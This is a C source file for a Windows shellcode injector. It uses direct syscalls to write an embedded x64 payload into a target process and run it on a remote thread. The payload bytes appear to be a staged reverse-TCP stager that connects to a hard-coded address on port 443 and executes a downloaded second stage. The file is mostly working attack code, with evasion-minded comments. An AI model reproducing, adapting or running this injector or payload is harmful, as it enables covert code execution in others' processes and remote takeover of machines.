#include <stdio.h>
#include <stdlib.h>
#include <windows.h>
#include "general.h"
#include "sys.h"

int main(int argc, char* argv[]) {
	unsigned char payload[] =
		"\xfc\x48\x83\xe4\xf0\xe8\xcc\x00\x00\x00\x41\x51\x41\x50"
		"\x52\x48\x31\xd2\x51\x65\x48\x8b\x52\x60\x56\x48\x8b\x52"
		"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
		"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
		"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
		"\x20\x8b\x42\x3c\x48\x01\xd0\x66\x81\x78\x18\x0b\x02\x0f"
		"\x85\x72\x00\x00\x00\x8b\x80\x88\x00\x00\x00\x48\x85\xc0"
		"\x74\x67\x48\x01\xd0\x8b\x48\x18\x44\x8b\x40\x20\x49\x01"
		"\xd0\x50\xe3\x56\x48\xff\xc9\x4d\x31\xc9\x41\x8b\x34\x88"
		"\x48\x01\xd6\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01\xc1"
		"\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1\x75\xd8"
		"\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c\x48\x44"
		"\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x41\x58\x48\x01"
		"\xd0\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a\x48\x83"
		"\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b\x12\xe9"
		"\x4b\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33\x32\x00"
		"\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00\x00\x49"
		"\x89\xe5\x49\xbc\x02\x00\x01\xbb\xc0\xa8\x01\x98\x41\x54"
		"\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07\xff\xd5"
		"\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29\x80\x6b"
		"\x00\xff\xd5\x6a\x0a\x41\x5e\x50\x50\x4d\x31\xc9\x4d\x31"
		"\xc0\x48\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41"
		"\xba\xea\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58"
		"\x4c\x89\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5"
		"\x85\xc0\x74\x0a\x49\xff\xce\x75\xe5\xe8\x93\x00\x00\x00"
		"\x48\x83\xec\x10\x48\x89\xe2\x4d\x31\xc9\x6a\x04\x41\x58"
		"\x48\x89\xf9\x41\xba\x02\xd9\xc8\x5f\xff\xd5\x83\xf8\x00"
		"\x7e\x55\x48\x83\xc4\x20\x5e\x89\xf6\x6a\x40\x41\x59\x68"
		"\x00\x10\x00\x00\x41\x58\x48\x89\xf2\x48\x31\xc9\x41\xba"
		"\x58\xa4\x53\xe5\xff\xd5\x48\x89\xc3\x49\x89\xc7\x4d\x31"
		"\xc9\x49\x89\xf0\x48\x89\xda\x48\x89\xf9\x41\xba\x02\xd9"
		"\xc8\x5f\xff\xd5\x83\xf8\x00\x7d\x28\x58\x41\x57\x59\x68"
		"\x00\x40\x00\x00\x41\x58\x6a\x00\x5a\x41\xba\x0b\x2f\x0f"
		"\x30\xff\xd5\x57\x59\x41\xba\x75\x6e\x4d\x61\xff\xd5\x49"
		"\xff\xce\xe9\x3c\xff\xff\xff\x48\x01\xc3\x48\x29\xc6\x48"
		"\x85\xf6\x75\xb4\x41\xff\xe7\x58\x6a\x00\x59\x49\xc7\xc2"
		"\xf0\xb5\xa2\x56\xff\xd5";
	SIZE_T PayloadSize = sizeof(payload);
	
	if (argc != 2) {
		printf("Usage: ./file.exe <PID>\n");
		return 0;
	}


	//
	// Get all SSNs
	//
	HMODULE hNtdll = LoadLibrary(L"ntdll.dll");
	if (!hNtdll) {
		warn("Couldn't open ntdll: Error %ld", GetLastError());
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtOpenProcess", &NtOpenProcessSSN, &NtOpenProcessAddr)) {
		warn("Couldn't get NtOpenProcess info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtAllocateVirtualMemory", &NtAllocateVirtualMemorySSN, &NtAllocateVirtualMemoryAddr)) {
		warn("Couldn't get NtAllocateVirtualMemory info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtWriteVirtualMemory", &NtWriteVirtualMemorySSN, &NtWriteVirtualMemoryAddr)) {
		warn("Couldn't get NtWriteVirtualMemory info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtCreateThreadEx", &NtCreateThreadExSSN, &NtCreateThreadExAddr)) {
		warn("Couldn't get NtCreateThreadEx info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtWaitForSingleObject", &NtWaitForSingleObjectSSN, &NtWaitForSingleObjectAddr)) {
		warn("Couldn't get NtWaitForSingleObject info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtProtectVirtualMemory", &NtProtectVirtualMemorySSN, &NtProtectVirtualMemoryAddr)) {
		warn("Couldn't get NtProtectVirtualMemory info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtQuerySystemInformation", &NtQuerySystemInformationSSN, &NtQuerySystemInformationAddr)) {
		warn("Couldn't get NtQuerySystemInformation info");
		return 0;
	}
	if (!FindSyscallInfo(hNtdll, "NtClose", &NtCloseSSN, &NtCloseAddr)) {
		warn("Couldn't get NtClose info");
		return 0;
	}


	
	//convert to direct syscall
	if (!FreeLibrary(hNtdll)) {
		warn("Couldn't close hNtdll: Error %ld", GetLastError());
		return 0;
	}
	
	//
	// begin injection
	//

	NTSTATUS STATUS;
	HANDLE hProcess = NULL;
	DWORD PID = 0;
	HANDLE hThread = NULL;
	PVOID buffer = NULL;
	

	OBJECT_ATTRIBUTES OA = { 0 };
	OA.Length = sizeof(OBJECT_ATTRIBUTES);
	CLIENT_ID CID = { 0 };


	//
// convert name from ansi to unicode
// do I really need all this, keep in ansi probably

	DWORD RequiredSize = MultiByteToWideChar(CP_ACP, 0, argv[1], -1, NULL, 0);
	LPWSTR lpProcNameW = (LPWSTR)malloc(RequiredSize * sizeof(wchar_t));

	if (!MultiByteToWideChar( //might need to convert to directsyscalls or make my own function 
		CP_ACP,
		MB_PRECOMPOSED,
		argv[1],
		-1, //sets to include null terminator
		lpProcNameW,
		RequiredSize
	)) {
		warn("Func name could not be converted to wide char: Error %ld", GetLastError());
		return 0;
	}

	//open process
	info("Finding Process...");
	if (!FindProcW(
		&hProcess,
		&PID,
		&OA,
		&CID,
		lpProcNameW,
		PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD
	)) {
		warn("FindProcW failed");
		free(lpProcNameW);
		return 0;
	}
	free(lpProcNameW);
	okay("Opened process");

	SIZE_T bufSize = PayloadSize; //ntallocate overwrites bufSize with allocated sizeS
	STATUS = NtAllocateVirtualMemory(
		hProcess,
		&buffer,
		0,
		& bufSize,
		MEM_RESERVE | MEM_COMMIT,
		PAGE_READWRITE
	);

	if (STATUS != STATUS_SUCCESS) {
		warn("Failed to allocated virtual memory: Error %08x", STATUS);
		NtClose(hProcess);
		return 0;
	
	}
	okay("Allocated Memory");

	//write payload
	STATUS = NtWriteVirtualMemory(
		hProcess,
		buffer,
		(PVOID)payload,
		PayloadSize,
		NULL
	);
	if (STATUS != STATUS_SUCCESS) {
		warn("Could not write to buffer: Error %08x", STATUS);
		NtClose(hProcess);
		return 0;
	}

	okay("Wrote to buffer");
	
	//change virtual memory protections from PAGE_READWRITE to PAGE_EXECUTE_READ
	ULONG old_protection = PAGE_READWRITE; //NtProtectVirutalMemory takes pointer to old protection
	STATUS = NtProtectVirtualMemory(
		hProcess,
		&buffer,
		&bufSize,
		PAGE_EXECUTE_READ,
		&old_protection
	);

	if (STATUS != STATUS_SUCCESS) {
		warn("Could not protect virtual memory: Error %08x", STATUS);
		NtClose(hProcess);
		return 0;
	}
	okay("Protected virtual memory");

	STATUS = NtCreateThreadEx(
		&hThread,
		THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | SYNCHRONIZE, //should be all needed to set rip
		&OA,
		hProcess,
		buffer,
		NULL,
		0, //invesigate save in suspended state
		0,
		0,
		0,
		NULL
	);
	if (STATUS != STATUS_SUCCESS) {
		warn("Could not create thread: Error %08x", STATUS);
		NtClose(hProcess);
		return 0;
	}

	//wait for thread execution
	info("Executing...");
	STATUS = NtWaitForSingleObject(hThread, 0, NULL);
	if (STATUS != STATUS_SUCCESS) {
		NtClose(hProcess);
		NtClose(hThread);
		warn("Wait for single object failed: Error %08x", STATUS);
		return 0;
	}

	okay("Cleaning up...\ngoodbye");
	NtClose(hProcess);
	NtClose(hThread);
	return 1;
}